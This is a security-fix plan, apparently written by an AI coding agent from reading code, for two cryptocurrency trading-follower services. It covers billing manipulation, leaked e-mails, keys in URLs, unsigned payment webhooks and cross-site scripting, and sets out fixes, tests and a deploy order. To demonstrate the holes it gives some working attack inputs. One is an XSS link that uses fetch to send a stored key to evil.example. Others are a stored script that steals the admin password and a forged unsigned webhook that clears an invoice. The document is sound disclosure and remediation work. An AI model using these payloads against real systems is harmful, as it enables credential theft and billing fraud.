# Account, billing and access security fixes: HL follower + Kraken follower
Planned 2026-12-23 by reading code only. HL = `C:/Users/loopy/hl-entry-recovery` (3400fa1, not live). KR = `C:/Users/loopy/kraken-nike-rocket-api` (872fa7c, LIVE, paying customers). Line numbers are for those commits. Nothing was run and no
live setting was seen. "Both" = same change in both repos.

## 0. Findings
| # | Finding | HL | KR |
|---|---|---|---|
| 1 | A customer can write any profit to their own bill (`/api/report-pnl`) | follower_endpoints 1114 | 1142 |
| 2 | 403 text gives out another customer's e-mail | 265 | 243 |
| 3 | setup-agent lifts any suspension; start-agent ignores suspensions | 1437, 1572 | 1464, 1566 |
| 4 | Service key in URLs, also sent to Coinbase | section 4 | section 4 |
| 5 | Legacy payment webhook accepts unsigned events | 1717 | 1711 |
| 6 | NEW: script injection on `/dashboard?key=` can steal a customer's key | main 1899, 2783, 3723 | main 2111, 2995, 3931 |
| 7 | NEW, KR only, worst: an anonymous caller can run script in the owner's `/admin` page | escaped already | admin_dashboard 830, 834, 840 |
| 8 | NEW: `/api/my-errors` and `/api/agent-logs` never check the key | 1970, 2009 | 1964, 2003 |
| 9 | NEW: `/test-email` is open to anyone and returns the owner's address | main 507 | main 542 |
| 10 | NEW: unpaid-debt check misses expired invoices and "Monthly fee overdue" | 236-270 | 211-250 |

Concrete requests for the new ones:
- **6:** a link `/dashboard?key=';fetch('https://evil.example/?'+localStorage.apiKey)//`. The key is put unescaped into `let currentApiKey = '{api_key}'`. A customer who clicks it sends their stored key to the attacker.
- **7:** `POST /api/log-error {"api_key":"x","error_type":"<script src=//evil.example></script>","error_message":"x"}`, no login. `error_type` is printed raw on `/admin`, and that page contains the admin password as a JS constant (KR 1722).
  When the owner opens `/admin`, the attacker gets the password: tiers, waivers, `/admin/reset-database`.
- **8:** `GET /api/my-errors?hours=9999` with `X-API-Key: system` returns the service's own rows, including `BILLING_DISCREPANCY` (other customers' ids, masked e-mails, profits). In KR some rows are stored under the plain user id
  (position_monitor 1282), so `X-API-Key: 7` reads user 7's. In HL my-errors today fails on a wrong column name.
- **9:** `GET /test-email`, repeated, mails the owner each time.
- **10:** a customer lets the charge expire (invoice `expired`), signs up with a new e-mail and the same wallet, and trades on.

Checked, no problem of this class: every other `/admin/*` and `/api/admin/*` route has the password or master key check; broadcast routes need the master key; acknowledge, confirm-execution, mark-failed, failed-signals and retry are limited
to the caller's own deliveries (retry can repeat a customer's own trade, only on their own account); register mails the key only to the account's own address; heartbeat, log-error and log-event only write log rows; portfolio routes read
only the key's own user; HL `/api/portfolio/deposit|withdraw` change only that customer's displayed figures, not billing; `/api/prices` is public.

## 1. `/api/report-pnl`: switch off (both)
**Behaviour:** always `410` with `{"detail": "This endpoint is retired. Trades are recorded automatically."}`. No key lookup, no body model, no DB dependency.
- `follower_endpoints.py`: replace `report_pnl` with a no-argument handler raising that HTTPException; delete `TradeReport`.
- `main.py` `root()`: remove `report_pnl`, `pay` and `webhook` from the listing.

**A caller does exist outside the two repos:** `C:/Users/loopy/kraken-follower-agent/kraken_follower_agent.py:425`, the old self-hosted agent. It sends `trade_id = nike_<unix time>`; KR's monitor writes `trade_<random>`. Before the KR
deploy the owner runs this read-only query: `SELECT user_id, COUNT(*), MAX(closed_at) FROM trades WHERE trade_id LIKE 'nike\_%' GROUP BY user_id;` No recent rows: deploy. Recent rows: a customer self-hosts and would stop being billed, so
stop and ask the owner.

**Not touched:** existing trades and profit totals. `trades`-based reports and the monitor stay as they are.
**Tests** (`tests/test_account_access.py`, new, both): 410 with a valid key, with no key, with a negative profit; user totals and trade count unchanged. **Risk:** none for hosted customers.

## 2 + 10. Unpaid-debt check on another account (both)
`check_wallet_abuse` (HL) / `check_kraken_account_abuse` (KR), same signature. For **every** matching other user (KR: change `.first()` to `.all()` and loop), blocked if any of:
- `existing_user.pending_invoice_id` is set (new; covers `expired`; test it first), or
- the existing `billing_invoices` query (`pending`, `overdue`) counts more than 0 (keep the query), or
- `suspension_reason`, lower-cased, contains `unpaid` or `overdue`.

Messages are constants with no e-mail and no amount:
- first two cases: `"This {wallet|Kraken account} has unpaid invoices on another account. Please pay them or contact support."`
- third case: today's "was previously suspended for non-payment. Please contact support." text. Log lines use the user id, not `block_reason` with an address.

**Must not change:** HL same-wallet renewal still skips this check; HL case-insensitive wallet match.
**Tests** (`test_account_access.py`): 403 text contains no `@`, no other user's e-mail and no `$`; `expired` invoice with `pending_invoice_id` set is blocked; "Monthly fee overdue" is blocked; KR: two matches where only the second owes is
blocked; a clean other account is allowed. **Risk:** a customer with an expired unpaid invoice can no longer open a second account. Intended.

**KR limit that this does not fix:** `fetch_kraken_account_uid` hashes recent fills, open orders and balances, so the "account id" changes whenever the customer trades. The check rarely matches a returning customer. See owner item B.

## 3. Suspension and restart (both)
How access changes today:
- `check_overdue_invoices` (billing_service 595): `agent_active=false`, reason `Unpaid invoice - agent paused`. It does **not** clear `access_granted`. So start-agent does set the agent active again for an unpaid customer. **But no trades
  follow:** the entry queries refuse while `pending_invoice_id` is set and `invoice_due_date` has passed (HL hosted_trading_loop 347, 984; KR 234, 479, 520). The harm is a dashboard that says "Active" while nothing trades.
- `GET /api/users/verify`: the only code that sets `access_granted=False`, reason `Monthly fee overdue`.
- The real payment handler (`process_webhook_payment`) restores only the first reason. A customer suspended by verify who **pays stays locked out** and today gets back only by re-running setup. So fixing setup alone would lock out paying
  customers: 3a, 3b and 3c must ship together.
- Admin restore forces access on. An overdue customer still gets no trades until the invoice is waived or paid. Keep.
- No code path writes a manual suspension; it can only be a hand-made DB change. Today setup lifts that too.

**Rule: a customer never lifts a suspension except a billing one, and only when nothing is overdue. Payment lifts both billing reasons. Only the admin lifts anything else.**

**3a. `follower_models.py`:** module constants `UNPAID_SUSPENSION = 'Unpaid invoice - agent paused'`, `OVERDUE_SUSPENSION = 'Monthly fee overdue'`, and a `User` method:
```python
def refresh_access(self):
    """None = may trade; 'unpaid' = an invoice is overdue; 'suspended' = only the admin can lift it.
    Lifts a billing suspension once nothing is overdue. The caller commits."""
    if not self.check_payment_status():
        return 'unpaid'
    never_suspended = not self.access_granted and not self.suspension_reason and not self.suspended_at
    if self.suspension_reason in (UNPAID_SUSPENSION, OVERDUE_SUSPENSION) or never_suspended:
        self.access_granted, self.suspended_at, self.suspension_reason = True, None, None
    return None if self.access_granted else 'suspended'
```
(`never_suspended` keeps old accounts with access off and no reason working as today.)

**3b. `follower_endpoints.py`:**
- `setup_agent`: replace the "Ensure access is granted" block with `blocked = user.refresh_access()`. **Always store the new credentials**, also when blocked: the key may be needed to close an open trade. When blocked, add `warning` to the
  success reply (HL: join to an existing warning with a space).
- `start_agent`: after the `credentials_set` check, call `refresh_access()`. When blocked: do not set `agent_active`, commit, return 200 `{"status": "error", "message": <text>, "agent_active": bool(user.agent_active)}`. The dashboard's
  existing `else` branch shows `message`, so no page change is needed.
- `verify_user`: `user.suspension_reason = user.suspension_reason or OVERDUE_SUSPENSION` (keep an earlier reason, so payment still restarts the agent).
- Texts: `MSG_UNPAID = "Your invoice is overdue. Trading starts again once it is paid."`, `MSG_SUSPENDED = "Your account is suspended. Please contact support."`
- KR `setup.html`: copy HL's `warningBox` and the `if (data.warning)` branch (HL setup.html 514-519, 577-580).

**3c. `billing_service_30day.py` `process_webhook_payment`, paid branch:** run its three UPDATEs in one `conn.transaction()`.
- First UPDATE: `... WHERE coinbase_charge_id = $1 AND COALESCE(status, '') <> 'paid' RETURNING id`, read with `fetchval`. No row = already paid: return True, no other write, no e-mail. (Coinbase sends `confirmed` and `completed`; two at
  once must not count the fee twice.) The confirmation e-mail goes after the commit.
- In the user UPDATE, `access_granted`, `suspended_at` and `suspension_reason` use `suspension_reason IN (both reasons)`. `agent_active` keeps testing only `Unpaid invoice - agent paused`.

**Must not change:** loop entry filters, CLOSE jobs for unpaid users, admin restore, the overdue scheduler, status banners.
**Tests:** `test_account_access.py`: setup and start for {paid-up, not-yet-due, overdue, "Unpaid" with nothing owed, "Monthly fee overdue" with nothing owed, manual reason, access off with no reason}: expected access, agent flag, message,
and credentials stored every time; verify keeps an earlier reason. `tests/test_payment_webhook.py` (new, both): the payment SQL run on SQLite through a `$n`->`?` adapter like `_AsyncConn` in HL `tests/test_hold_ui.py` (add `transaction()`;
stub `asyncpg` in `sys.modules`): each reason restored, a manual reason not restored, second delivery changes nothing and mails nothing.
**Risk:** an overdue customer pressing Start sees the unpaid message instead of a false "Active".

## 4 + 6. Service key out of URLs (both)
**Design:** new links carry the key after `#` (`/dashboard#key=nk_...`); browsers never send that part to a server. Old `?key=` links keep working. One small script stores the key in `localStorage.apiKey` (already used today) and cleans the
address bar before anything else loads. Pages move between each other with no key.

**4a. New `static/key_intake.js`,** byte-identical in both repos, served by the existing `/static/{filename}` route:
```js
(function () {
  var h = new URLSearchParams(location.hash.slice(1)), q = new URLSearchParams(location.search);
  var k = (h.get('key') || q.get('key') || '').trim();
  if (!/^nk_[A-Za-z0-9_-]+$/.test(k)) k = '';
  if (h.has('key') || q.has('key')) {
    h.delete('key'); q.delete('key');
    var qs = q.toString(), hs = h.toString();
    history.replaceState(null, '', location.pathname + (qs ? '?' + qs : '') + (hs ? '#' + hs : ''));
  }
  if (k) { try { localStorage.setItem('apiKey', k); } catch (e) {} }
  window.nrKeyFromUrl = k;
  window.nrKey = function () {
    if (k) return k;
    try { return localStorage.getItem('apiKey') || ''; } catch (e) { return ''; }
  };
})();
```
Load it as `<script src="/static/key_intake.js"></script>` right after the charset meta, before any font or stylesheet link, in `setup.html`, `login.html` and the dashboard.

**4b. `main.py`:**
- Helper `_page(content, status_code=200)` returning `HTMLResponse(content, status_code, headers={'Referrer-Policy': 'no-referrer'})`. Use it for `/signup`, `/setup`, `/login`, `/access`, `/dashboard` and every HTML return of `/admin`. **Do
  not add an HTTP middleware:** it would wrap the live signal broadcast too.
- `portfolio_dashboard`: stop reading the key. `value="{api_key}"` -> `value=""`; `let currentApiKey = '{api_key}'` -> `let currentApiKey = window.nrKey();`. Keep the `f"""` prefix and all doubled braces. This closes finding 6. The existing
  "On page load" block then logs in, also after a refresh. Keep `html = f"""..."""` as an assignment (a test finds it so).
- `logout()`: also set `window.nrKey = function() {{ return ''; }};`.
- Every `'/setup?key=' + currentApiKey + '"` in the dashboard becomes a plain `/setup` link. HL: 3766, 3773, 3808, 3830, 3983, 5203, 5215, 5236, 5248. KR: 4000, 4153, 5383, 5395. In HL edit `displayAgentStatus` and `checkAgentStatus` as
  pairs (3808 with 5203, 3830 with 5236): their banner strings must stay byte-identical.
- API calls: drop `key=` and send `headers: {{'X-API-Key': currentApiKey}}`. balance-summary (HL 3898, 4117; KR 4068, 4287), transactions (4343/4351; 4513/4521, URL now starts `?limit=`), equity-curve (4389; 4559), open-positions (4585;
  4755).
- CSV buttons (HL 5419-5432, KR 5566-5579): a page link cannot send a header. Add `downloadCsv(path, filename)`: fetch with the header; if `!r.ok` throw; else blob -> object URL -> temporary `<a download>` click -> revoke after 1 s; on
  error `alert('Could not download the file. Please try again.')`. Names: `trades_<year>_<month>.csv`, `trades_<year>.csv`.
- `get_open_positions`: read the header first, then `key`.
- Built-in fallback login page (HL 1856, KR 2068; **not** an f-string, single braces): store the typed key in `localStorage`, then go to `/dashboard`.

**4c. `setup.html`, `login.html`:**
- setup: prefill from `window.nrKey()` instead of the URL block. On a successful reply, first `localStorage.setItem('apiKey', apiKey)` in a try block (the typed key may differ from the stored one). Redirect and `warningBox` link go to `/dashboard`.
- login: prefill from `window.nrKeyFromUrl` only. On submit store the key, then go to `/dashboard`.

**4d. Backend:**
- `portfolio_api.py`: monthly-csv (both) and KR yearly-csv: `key: str = ""`, then `key = request.headers.get("X-API-Key") or key`, 401 if empty (put parameters without a default first). HL yearly already does this.
- `billing_endpoints_30day.py` `/status`, `/cycles`: header first, `key: str = Query("")` still accepted, 401 if neither.
- `start_agent` not-configured reply: `"redirect": "/setup"`.
- E-mail links to `#key=`: `email_service.py` 35, 36, 203, 204; `billing_service_30day.py` 664, 857, 919.
- Coinbase (`billing_service_30day.py` 377-389): `redirect_url` `{BASE_URL}/dashboard?payment=success`, `cancel_url` `...?payment=canceled`; delete `api_key` from `metadata` (nothing reads it).
- `/api/pay/{api_key}`: keep both existing replies ("No payment due", "Invoice already exists"). Delete the part that creates a Coinbase charge (it sends the full key and e-mail to Coinbase, and the real handler cannot match such a charge).
  In its place return `{"message": "Your invoice is not ready yet. Please contact support.", "amount": pending_amount}`. That state should not occur: invoice id and amount are always set together.

**What remains exposed, honestly:** keys in old e-mails, browser history, Railway request logs and past Coinbase charges stay valid; opening an old `?key=` link still puts the key in one request log line; the welcome e-mail still shows the
key; the key sits in `localStorage`, so anyone using that browser profile, or any script on our pages, can read it; there is no way to replace a key (owner item C). The admin password still travels in `/admin?password=`.

**Tests** (`tests/test_key_not_in_urls.py`, new, both; node for JS, as in HL `test_hold_ui._node`): intake script with `?key=`, `#key=`, both, `&payment=success` kept, a bad key ignored but removed, `#funding-help` untouched, blocked
storage; rendered dashboard contains neither `?key=` nor `&key=`, loads the script before the font links, its scripts pass `node --check`; a hostile `key` value never appears in the page; e-mail builders (stub `requests.post`) contain
`#key=` and no `?key=`; Coinbase payload contains no `nk_`; CSV and billing routes accept header or `?key=` and give 401 for neither; page routes send the Referrer-Policy header.
**Existing HL test to update on purpose:** `tests/test_master_close.py:890-905` pins the dashboard's hash and asserts `nk_x` is in the page. Set the new hash and assert `nk_x` is absent. Run `tests/test_hold_ui.py` unchanged.
**Risk:** a customer who opens the return page from Coinbase in a different browser sees the login screen. A mail app that drops `#...` also lands there; the key is in the e-mail text. Tabs left open keep working because `?key=` stays accepted.

## 5. Coinbase webhook (both)
The real handler checks the raw body correctly. It fails open in one case: `verify_coinbase_signature` returns True with no secret when `is_production()` is False, and the handler then also accepts a wrong signature. `is_production()` is
False when `ENVIRONMENT`, `RAILWAY_ENVIRONMENT` and `RAILWAY_PROJECT_ID` are all missing, so missing settings switch checking **off**. In production a missing secret gives 401 there, while the legacy route accepts everything: `POST /api/payments/webhook {"event":{"type":"charge:confirmed","data":{"id":"x","metadata":{"user_id":"7"}}}}` clears user 7's invoice and
restores access. With the secret set, legacy re-serialises the JSON, so a genuine event would very likely fail its check, and the error is swallowed into a 200 reply.

**Behaviour:**
- `billing_endpoints_30day.py`: `verify_coinbase_signature` returns False without a secret, everywhere, and compares **bytes** (`expected.encode()`, `(signature or '').encode()`) so odd characters cannot raise. In `coinbase_webhook`: no
  secret -> log an error, 503; bad signature -> 401, always. Remove the dev bypass and unused `is_production` import. A non-object JSON body -> 400.
- `follower_endpoints.py`: the legacy route stays as an address only: `async def coinbase_webhook_legacy(request: Request)` which imports `coinbase_webhook` from `billing_endpoints_30day` inside the function and returns `await
  coinbase_webhook(request)`. Do not remove the URL: it may be the one registered at Coinbase. Delete its old body and `COINBASE_WEBHOOK_SECRET` there; remove `COINBASE_API_KEY`, `hashlib`, `Payment` and similar only if grep shows no other
  use.
- HL `tests/conftest.py` and `tools/run_gates.py` scrub `COINBASE_COMMERCE_WEBHOOK_SECRET`; the code reads `COINBASE_WEBHOOK_SECRET`. Add the right name (KR already has it in both).

**Tests** (`test_payment_webhook.py`, both URLs each; stub `main.get_db_pool` in `sys.modules`): no secret -> 503 with and without Railway variables; wrong, missing and non-ASCII signature -> 401; raw body with unusual spacing and a correct
signature -> 200 and paid once; the unsigned request above changes nothing; the same event on both URLs counts the fee once.
**Risk, the main one in this plan:** if live Coinbase calls the legacy URL and the secret is not set, payments are recorded today only because nothing is checked. After the deploy they get 503 until the secret is set. Do owner item A **before** the KR deploy.

## 7, 8, 9. Small fixes
- **7 (KR `admin_dashboard.py`, first to ship):** copy HL's `_esc` helper (HL 338) and use it for `error_type` at 830 and 834 and the API-key text at 840 (`_esc((error.get('api_key') or 'N/A')[:15])`). Test in `tests/test_admin_static.py`:
  `generate_admin_html` with `<script>` in `error_type` and `api_key` yields no raw `<script>` from them (stub `psycopg2` in `sys.modules`; compare with a clean render).
- **8 (both):** `get_agent_logs` and `get_my_errors` take `user: User = Depends(verify_user_key)` and query with `user.api_key`. Test: `X-API-Key: system`, `7` and `unknown` -> 404 and no DB connection opened. Leave HL's column bug alone.
- **9 (both):** `/test-email` takes `password: str = ""` and `x_admin_key: Optional[str] = Header(None)`; unless `admin_password_ok(x_admin_key or password)` -> 401. Reply without the `to` field. Static test in `test_key_not_in_urls.py`
  (builder B): the check precedes the send.

## Order, gates, rollout
1. KR hotfix, alone: finding 7. No customer effect. The owner should not open `/admin` until it is live. Then look at `/admin`: if any strange entry is in the error list, change `ADMIN_PASSWORD`.
2. HL: everything else, on its branch. Register the three new test files in `tools/run_gates.py` `TESTS`. Gate must print `GATES PASS`.
3. KR: the same on a new branch from main, gate, one fresh money-safety review.
4. KR live deploy after owner item A and the report-pnl query. Sections 3, 4 and 5 go in one deploy, since pages and API depend on each other. Check afterwards: an old `?key=` link logs in and the address clears; both CSV buttons; Start and
   Stop; an unsigned POST to each webhook URL gives 401.
5. Rollback = previous build, no migration. Customers with new `#key=` e-mails would then type their key at the login screen.

Update HL `CLAUDE.md` gotcha 1 (the f-string now has **no** interpolation) and gotcha 4 (renewal at `/setup`), and add a `docs/progress/` note in each repo. `main.py` holds the owner's e-mail: use Read/Grep/Edit on it, not shell commands.

**(a) Owner items**
- **A. Needed before the KR deploy:** in Coinbase Commerce, see which webhook URL is registered, and confirm that `COINBASE_WEBHOOK_SECRET` exists on Railway (name only, never paste the value). Recommendation: register
  `/api/billing/webhook/coinbase`, set the secret, then deploy.
- **B. KR account identity:** recommendation: a separate small task to use Kraken's own `accountUid`. The admin route `/api/admin/test-kraken-uid` shows whether customers' keys can read it. The same task should stop a customer switching to
  another Kraken account during an open trade (HL blocks this, KR does not; it can lose that trade's profit from billing). Do not add a plain block now: it would also stop a customer renewing a dead key.
- **C. Replacing keys:** recommendation: yes, later, as its own task: a "new key" button that mails a fresh key.

Seen, not in this plan: `waive-invoice` uses `UPDATE ... ORDER BY ... LIMIT`, which Postgres rejects, so it answers 500 after the invoice was already cleared; a customer whose charge expired gets no reminder and has no working payment link.

**(b) Identical in both repos:** 1, 3a, 3b start/verify, 3c, 4a, 4c login, 4d billing/e-mail/Coinbase/pay, 5, 8, 9, and the new tests apart from credential fields. Different: 2 (function, wording, KR loop), 3b setup, 4b line numbers and
HL's extra expired banners, 4d CSV, 7 (KR only).

**(c) File ownership, per repo (two builders at most):**
- Builder A, backend: `follower_models.py`, `follower_endpoints.py`, `billing_endpoints_30day.py`, `billing_service_30day.py`, `portfolio_api.py`, `email_service.py`, `tests/test_account_access.py`, `tests/test_payment_webhook.py`,
  `tests/conftest.py`, `tools/run_gates.py`; KR also `admin_dashboard.py` and `tests/test_admin_static.py`.
- Builder B, pages: `main.py`, `setup.html`, `login.html`, `static/key_intake.js`, `tests/test_key_not_in_urls.py`, `CLAUDE.md`; HL also `tests/test_master_close.py`. `signup.html` needs no change. B's backend tests pass only after A's work
  is merged.
